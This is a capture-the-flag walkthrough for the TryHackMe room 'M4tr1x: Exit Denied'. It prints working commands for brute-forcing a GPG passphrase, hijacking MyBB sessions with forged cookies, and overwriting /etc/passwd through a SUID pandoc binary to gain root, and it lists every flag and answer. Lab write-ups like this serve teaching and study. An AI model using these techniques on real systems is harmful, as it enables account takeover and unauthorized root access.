# TryHackMe — M4tr1x: Exit Denied

> **A step-by-step walkthrough covering web enumeration, GPG decryption, MyBB session analysis, custom SSH-TOTP authentication, and SUID `pandoc` privilege escalation.**

| Field | Value |
|---|---|
| Platform | TryHackMe |
| Room | M4tr1x: Exit Denied |
| Author | SPARK |
| Target OS | Ubuntu Linux |
| Main services | HTTP, SSH, MariaDB |
| Initial access | MyBB `login_key` abuse and custom SSH-TOTP |
| Privilege escalation | SUID `pandoc` |

> [!WARNING]
> **Spoilers ahead.** This README contains the complete solution path and all room answers, including flags. It is intended for readers who have already attempted the room or are studying the techniques after completing it.
>
> **Authorized-lab use only.** All commands and credentials below belong to the isolated TryHackMe room. Never test these techniques against systems unless you have explicit authorization.

---

## Table of contents

- [1. Overview](#1-overview)
- [2. Initial reconnaissance](#2-initial-reconnaissance)
- [3. Find the Keymaker path](#3-find-the-keymaker-path)
- [4. Recover the encrypted SQL password](#4-recover-the-encrypted-sql-password)
- [5. Enumerate MariaDB and MyBB accounts](#5-enumerate-mariadb-and-mybb-accounts)
- [6. Access BlackCat's attachments](#6-access-blackcats-attachments)
- [7. Reverse the SSH-TOTP mechanism](#7-reverse-the-ssh-totp-mechanism)
- [8. Obtain SSH access as `architect`](#8-obtain-ssh-access-as-architect)
- [9. Read the user flag](#9-read-the-user-flag)
- [10. Escalate privileges with SUID `pandoc`](#10-escalate-privileges-with-suid-pandoc)
- [11. Retrieve the root flag](#11-retrieve-the-root-flag)
- [12. Recover the ACP PIN and web flag](#12-recover-the-acp-pin-and-web-flag)
- [13. Final answers](#13-final-answers)
- [14. Key takeaways](#14-key-takeaways)

---

## 1. Overview

The room is a multi-stage Linux and web challenge. The path starts with a MyBB forum and a hidden bug-bounty page, moves through an encrypted file and a custom plugin database, and eventually reaches SSH through a non-standard time-based one-time-password implementation.

The complete attack chain was:

1. Enumerate the target's TCP services and web content.
2. Find `/bugbountyHQ` and inspect the report panel.
3. Decode the hidden A1Z26 message and binary Keymaker path.
4. Recover the GPG passphrase for `p.txt.gpg` and decrypt the MariaDB password.
5. Query `modManagerv2.members` to obtain MyBB `login_key` values.
6. Authenticate as BlackCat and download the account's attachments.
7. Reverse the SSH-TOTP algorithm using the PDF, Python scripts, and diagrams.
8. Authenticate to SSH as `architect` using a calculated OTP.
9. Abuse the SUID `pandoc` binary to modify the root entry in `/etc/passwd`.
10. Execute the root flag script and inspect the root-owned configuration files for the remaining answers.

The target address shown in the command examples below was the address assigned during this session. TryHackMe instances can receive a different address after a restart, so set `IP` to the address displayed by your current instance:

```bash
export IP=<TARGET_IP>
```

## 2. Initial reconnaissance

A full TCP scan identified three relevant services:

| Port | Service | Observed service information |
|---:|---|---|
| 22 | SSH | OpenSSH 8.2p1 |
| 80 | HTTP | Apache 2.4.41; site title `Linux-Bay` |
| 3306 | MariaDB | MariaDB 10.3.39 |

The scan command was:

```bash
nmap -sC -sV -p- -oN nmap-full.txt "$IP"
```

The web application was a MyBB forum. Directory enumeration revealed several interesting paths, including `/admin/`, `/adminlogon`, `/analyse`, `/archive/`, `/flag`, `/install/`, and `/task.php`.

A forum post in the **Bug Bounty Program** thread mentioned the following path:

```text
/bugbountyHQ
```

The route returned a disabled bug-report form. Its form action referenced `/reportPanel.php`, which exposed a report listing and a hidden message containing clues for the next stage.

## 3. Find the Keymaker path

The hidden report contained a sequence of numbers. Interpreting the numbers using A1Z26 (`1 = A`, `2 = B`, and so on) revealed:

```text
A PERMUTATION OF ONLY THE ENGLISH LETTERS WILL OPEN THE LOCKS
```

The same report contained a binary-looking URL path:

```text
/0100101101100101011110010110110101100001011010110110010101110010
```

Splitting the binary string into 8-bit groups and converting each group to ASCII produced:

```text
Keymaker
```

Opening that path returned a page with obfuscated JavaScript. Extracting the Latin letters from the obfuscated value produced:

```text
ofqxvg
```

The report's permutation hint indicated that the six letters should be rearranged. The search space was small:

```text
6! = 720 permutations
```

The correct GPG passphrase was later recovered as:

```text
fvgoxq
```

## 4. Recover the encrypted SQL password

The `/devBuilds/` directory exposed these files:

```text
modManagerv1.plugin
modManagerv2.plugin
modManagerv3.plugin
p.txt.gpg
```

The `modManagerv2.plugin` source referenced a password file at `inc/tools/manage/SQL/p.txt` and showed a MariaDB connection using the database user `mod`. This linked the encrypted file `p.txt.gpg` to the database credentials.

The encrypted file was identified as GPG symmetric-encryption data using AES-256. The following Python script tries every permutation of the six extracted letters and stops when GPG successfully decrypts the file:

```python
import itertools
import subprocess

letters = "ofqxvg"

for candidate_tuple in itertools.permutations(letters):
    candidate = "".join(candidate_tuple)

    result = subprocess.run(
        [
            "gpg", "--batch", "--yes",
            "--pinentry-mode", "loopback",
            "--passphrase-fd", "0",
            "--output", "/tmp/p.txt",
            "--decrypt", "p.txt.gpg",
        ],
        input=(candidate + "\n").encode(),
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )

    if result.returncode == 0:
        print("[+] GPG passphrase:", candidate)
        with open("/tmp/p.txt", "r", encoding="utf-8") as decrypted:
            print(decrypted.read())
        break
```

The recovered values were:

| Item | Value |
|---|---|
| GPG passphrase | `fvgoxq` |
| Decrypted MariaDB password | `myS3CR3TPa55` |
| MariaDB username | `mod` |
| Encrypted filename | `p.txt.gpg` |

## 5. Enumerate MariaDB and MyBB accounts

The first MariaDB connection attempt failed with a TLS/SSL error because the client required SSL while the target server did not support it. The connection succeeded after disabling SSL for this lab connection:

```bash
mariadb --skip-ssl -h "$IP" -P 3306 -u mod -p
```

Enter the recovered password:

```text
myS3CR3TPa55
```

List the databases:

```sql
SHOW DATABASES;
```

The relevant database was `modManagerv2`. It contained a single table named `members`:

```sql
USE modManagerv2;
SHOW TABLES;
DESCRIBE members;
```

The table contained two columns:

```text
user       varchar(100)
login_key  varchar(100)
```

### 5.1 Recover Ellie's login key

Query the account directly:

```sql
SELECT user, login_key
FROM members
WHERE user = 'Ellie';
```

The returned key was:

```text
G9KY2siJp9OOymdCiQclQn9UhxL6rSpoA3MXHCDgvHCcrCOOuT
```

Ellie's UID was `35`, found through the forum member list. MyBB's persistent login cookie used the format `UID_login_key`, so the account could be accessed by supplying the corresponding `mybbuser` cookie:

```bash
TARGET_UID=35
LOGIN_KEY='G9KY2siJp9OOymdCiQclQn9UhxL6rSpoA3MXHCDgvHCcrCOOuT'

curl -sS \
  -H "Cookie: mybbuser=${TARGET_UID}_${LOGIN_KEY}" \
  "http://${IP}/usercp.php" \
  -o /tmp/ellie-usercp.html
```

The returned page showed Ellie as the authenticated user. Her inbox and sent folder did not contain the useful attachments, so the next step was to inspect another forum account.

> **Shell note:** `UID` is a reserved, read-only Bash variable. Use a name such as `TARGET_UID` instead.

### 5.2 Recover BlackCat's login key

Query BlackCat's row:

```sql
SELECT user, login_key
FROM members
WHERE user = 'BlackCat';
```

The returned key was:

```text
JY1Avl8cqCMkIFprMxWbTxwf8dSkiv7GJHzlPDWJWWg9gnG3FB
```

BlackCat's UID was `7`. Use the cookie to open the account's attachment manager:

```bash
BC_KEY='JY1Avl8cqCMkIFprMxWbTxwf8dSkiv7GJHzlPDWJWWg9gnG3FB'

curl -sS \
  -H "Cookie: mybbuser=7_${BC_KEY}" \
  "http://${IP}/usercp.php?action=attachments" \
  -o /tmp/blackcat-attachments.html
```

## 6. Access BlackCat's attachments

The attachment manager listed seven files:

| Attachment ID | Filename |
|---:|---|
| 766 | `testing.zip` |
| 633 | `hardwareToken.jpg` |
| 632 | `DevTools.zip` |
| 543 | `Releases.txt` |
| 309 | `Low-Level SSH-TOTP Diagram.png` |
| 306 | `High-Level SSH-TOTP Diagram.png` |
| 201 | `SSH-TOTP documentation.pdf` |

Download the attachments using the authenticated cookie:

```bash
mkdir -p blackcat_files
cd blackcat_files

COOKIE="mybbuser=7_${BC_KEY}"

curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=766" -o testing.zip
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=633" -o hardwareToken.jpg
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=632" -o DevTools.zip
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=543" -o Releases.txt
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=309" -o "Low-Level SSH-TOTP Diagram.png"
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=306" -o "High-Level SSH-TOTP Diagram.png"
curl -fLsS -H "Cookie: ${COOKIE}" "http://${IP}/attachment.php?aid=201" -o "SSH-TOTP documentation.pdf"
```

Extract both ZIP files:

```bash
unzip -o testing.zip -d testing
unzip -o DevTools.zip -d DevTools
```

The archives contained:

- `testing.zip`: `hardwareToken.jpg` and `testing.png`.
- `DevTools.zip`: `timeSimulatorClient.py` and `ntp_syncer.py`.

The PDF could be converted to text with:

```bash
pdftotext -layout "SSH-TOTP documentation.pdf" ssh-doc.txt
cat ssh-doc.txt
```

The documentation described **SSH-TOTP alpha 1.5**, an experimental SSH authentication scheme based on a shared secret and time-derived values.

## 7. Reverse the SSH-TOTP mechanism

The documentation described the calculation in four stages:

1. Multiply three different time-source values to create the Computed Time Token (CTT).
2. XOR the CTT with the Shared Secret Token (SST) to create the Unhashed Code (UC).
3. Hash the UC with SHA-256 to create the Hashed Code (HC).
4. Truncate the hash to create the short-lived SSH password.

The password changed every 60 seconds.

### 7.1 Identify the time sources

The `timeSimulatorClient.py` file listed five virtual country offsets:

| Source | Hour offset | Minute offset |
|---|---:|---:|
| Ukraine | +4 | +43 |
| Germany | +13 | +55 |
| England | +9 | +19 |
| Nigeria | +1 | +06 |
| Denmark | -5 | +18 |

For each source, the client adjusted the current time and converted it to a numeric day-hour-minute token using `%d%H%M`:

```python
CurrentTime = int(now.strftime("%d%H%M"))
```

The `Releases.txt` file explained that the project had moved away from seconds and microseconds and was temporarily using day, hour, and minute units instead.

### 7.2 Identify the candidate shared secrets

The hardware-token image and `testing.png` exposed three candidate Shared Secret Tokens:

```python
SECRETS = [
    128939448577488,
    592988748673453,
    792513759492579,
]
```

Three of the five time sources were selected for each calculation. There are ten possible three-source combinations (`5 choose 3`). With three candidate secrets, that gives 30 source/secret combinations for a time window.

### 7.3 Reconstruct the calculation

The calculation follows the documented design and the client implementation:

```python
from hashlib import sha256

# CA, CB and CC are the three selected %d%H%M time tokens.
CTT = CA * CB * CC
UC = CTT ^ SST
HC = sha256(repr(UC).encode("utf-8")).hexdigest()
OTP = HC[22:44]
```

The exact truncation range, `[22:44]`, was present in the supplied Python client.

### 7.4 Find the working combination

The successful SSH parameters recovered during testing were:

| Parameter | Value |
|---|---|
| SSH username | `architect` |
| Time sources | Ukraine, Nigeria, Denmark |
| Shared Secret Token | `792513759492579` |
| Algorithm name | `SSH-TOTP` |

The NTP synchronization and accurate minute boundary were important. A stale or locally generated time value could produce an invalid OTP.

## 8. Obtain SSH access as `architect`

After calculating the current OTP, the SSH login succeeded:

```bash
ssh architect@"$IP"
```

The password prompt expected the current calculated OTP. Because the value changed every 60 seconds, the connection needed to be made promptly after generating it.

The successful session identified the account as:

```text
uid=1000(architect) gid=1000(architect)
```

## 9. Read the user flag

The home directory contained the user flag file:

```bash
cat /home/architect/user.txt
```

The returned value was:

```text
fL4g{Ia]\/[mBEGYngn1nGT0bel13v3}
```

The account also contained `helloVisitor.txt`, a Matrix-themed message from the Architect. It provided narrative context but was not required for the SSH authentication step.

## 10. Escalate privileges with SUID `pandoc`

Enumerating SUID binaries revealed an unusual entry:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Relevant output:

```text
/usr/bin/pandoc
```

Its permissions were:

```text
-rwsr-sr-x 1 root root 80908912 Mar 8 2021 /usr/bin/pandoc
```

The `s` in the owner's execute position indicated that the binary had the SUID bit set. Since the binary was owned by root, it ran with the file owner's effective privileges.

The exploitable behavior was that this SUID program could write an output file to a privileged destination. The technique used in this room was to have Pandoc convert a prepared input file and write the result to `/etc/passwd`.

### 10.1 Generate a root password hash

A SHA-512 crypt hash was generated for a password chosen for this disposable lab instance:

```bash
openssl passwd -6 -salt M4tr1x -stdin
```

The password used during this session was:

```text
M4tr1xRoot2026!
```

### 10.2 Prepare a modified `/etc/passwd`

The original `/etc/passwd` contents were read through SSH. Only the password field in the `root` entry was replaced with the generated hash; the other entries were preserved.

The modified contents were uploaded to:

```text
/home/architect/passwd.md
```

An important issue appeared in the first attempt: Pandoc's Markdown parser interpreted unescaped dollar signs in the password hash as math delimiters. This corrupted the hash. Escaping the dollar signs before conversion preserved the literal hash:

```python
fields[1] = root_hash.replace("$", r"\$")
```

### 10.3 Write the modified file with SUID Pandoc

The prepared Markdown file was converted to plain text and written to `/etc/passwd`:

```bash
/usr/bin/pandoc \
  -f markdown+hard_line_breaks \
  -t plain \
  --wrap=none \
  /home/architect/passwd.md \
  -o /etc/passwd
```

The output verified that the file remained owned by root and that the new root hash was present:

```text
Owner: root | Group: root | Mode: 644
root:$6$M4tr1x$...:0:0:root:/root:/bin/bash
```

### 10.4 Become root

The newly selected password was then used with `su`:

```bash
su - root
```

The identity check confirmed root access:

```text
uid=0(root) gid=0(root) groups=0(root)
```

## 11. Retrieve the root flag

Root enumeration revealed an unusual Python file in `/etc`:

```text
/etc/-- -root.py
```

Running it initially failed because the Python package `progress` was missing:

```text
ModuleNotFoundError: No module named 'progress'
```

Rather than modifying the target's Python installation, a temporary compatibility shim was created in memory. It supplied the `progress.bar.FillingSquaresBar` class required by the script and then executed the original file with `runpy.run_path`.

The important part of the root script was:

```python
key = 82
flag = (9087 ^ 75 ^ 90 ^ 175 ^ 52 * 13 * 19 - 18 * 2 + key)

print('Flag{R3ALw0r1D' + str(flag) + 'Ez09WExit}')
```

The expression evaluated to `4507`, and the script printed:

```text
Flag{R3ALw0r1D4507Ez09WExit}
```

## 12. Recover the ACP PIN and web flag

### 12.1 Admin ACP PIN

Root enumeration exposed `/etc/bigpaul.txt`. Its relevant contents were:

```text
web login:
bigpaul = ilovemywifeandgirlfriend022366
ACP Pin = 101754⊕123435+689511
```

Evaluate the XOR first, then add the final value:

```text
101754 XOR 123435 = 28497
28497 + 689511 = 718008
```

This result matched the MyBB configuration entry:

```php
$config['secret_pin'] = '718008';
```

Therefore, the Admin ACP PIN was:

```text
718008
```

### 12.2 Web flag

The web flag was recovered from the MyBB database cache file. Searching printable strings in the cache exposed the flag-shaped value. The exact result verified during the room session was:

```text
fL4g{|amFre3N0w}
```

## 13. Final answers

| Room question | Answer |
|---|---|
| Where did the white rabbit lead you? | `/bugbountyHQ` |
| Name of the interesting plugin | `modManagerv2` |
| Name of the encrypted file | `p.txt.gpg` |
| Keymaker destination | `/0100101101100101011110010110110101100001011010110110010101110010` |
| Ellie's login key | `G9KY2siJp9OOymdCiQclQn9UhxL6rSpoA3MXHCDgvHCcrCOOuT` |
| Secret algorithm | `SSH-TOTP` |
| SSH username | `architect` |
| User flag | `fL4g{Ia]\/[mBEGYngn1nGT0bel13v3}` |
| Root flag | `Flag{R3ALw0r1D4507Ez09WExit}` |
| Admin ACP PIN | `718008` |
| Web flag | `fL4g{|amFre3N0w}` |

## 14. Key takeaways

- Follow clues across the application rather than treating each discovered endpoint as an isolated finding.
- Plugin source code can reveal database credentials and expose the purpose of otherwise unusual database tables.
- MyBB `login_key` values are security-sensitive because they participate in persistent-login cookies. Exposing them can allow account impersonation.
- Attachments and internal documentation can reveal authentication designs that are not visible from the main web application.
- Reproducing a time-based OTP requires exact time synchronization, correct offsets, correct formatting, precise integer conversion, correct hash input encoding, and the correct truncation range.
- A root-owned SUID binary that accepts attacker-controlled input and writes to a privileged output path can create a privilege-escalation vulnerability.
- Always preserve the original account entries when demonstrating an `/etc/passwd` modification, and perform this only inside an authorized disposable lab.

---

**Room completed.**
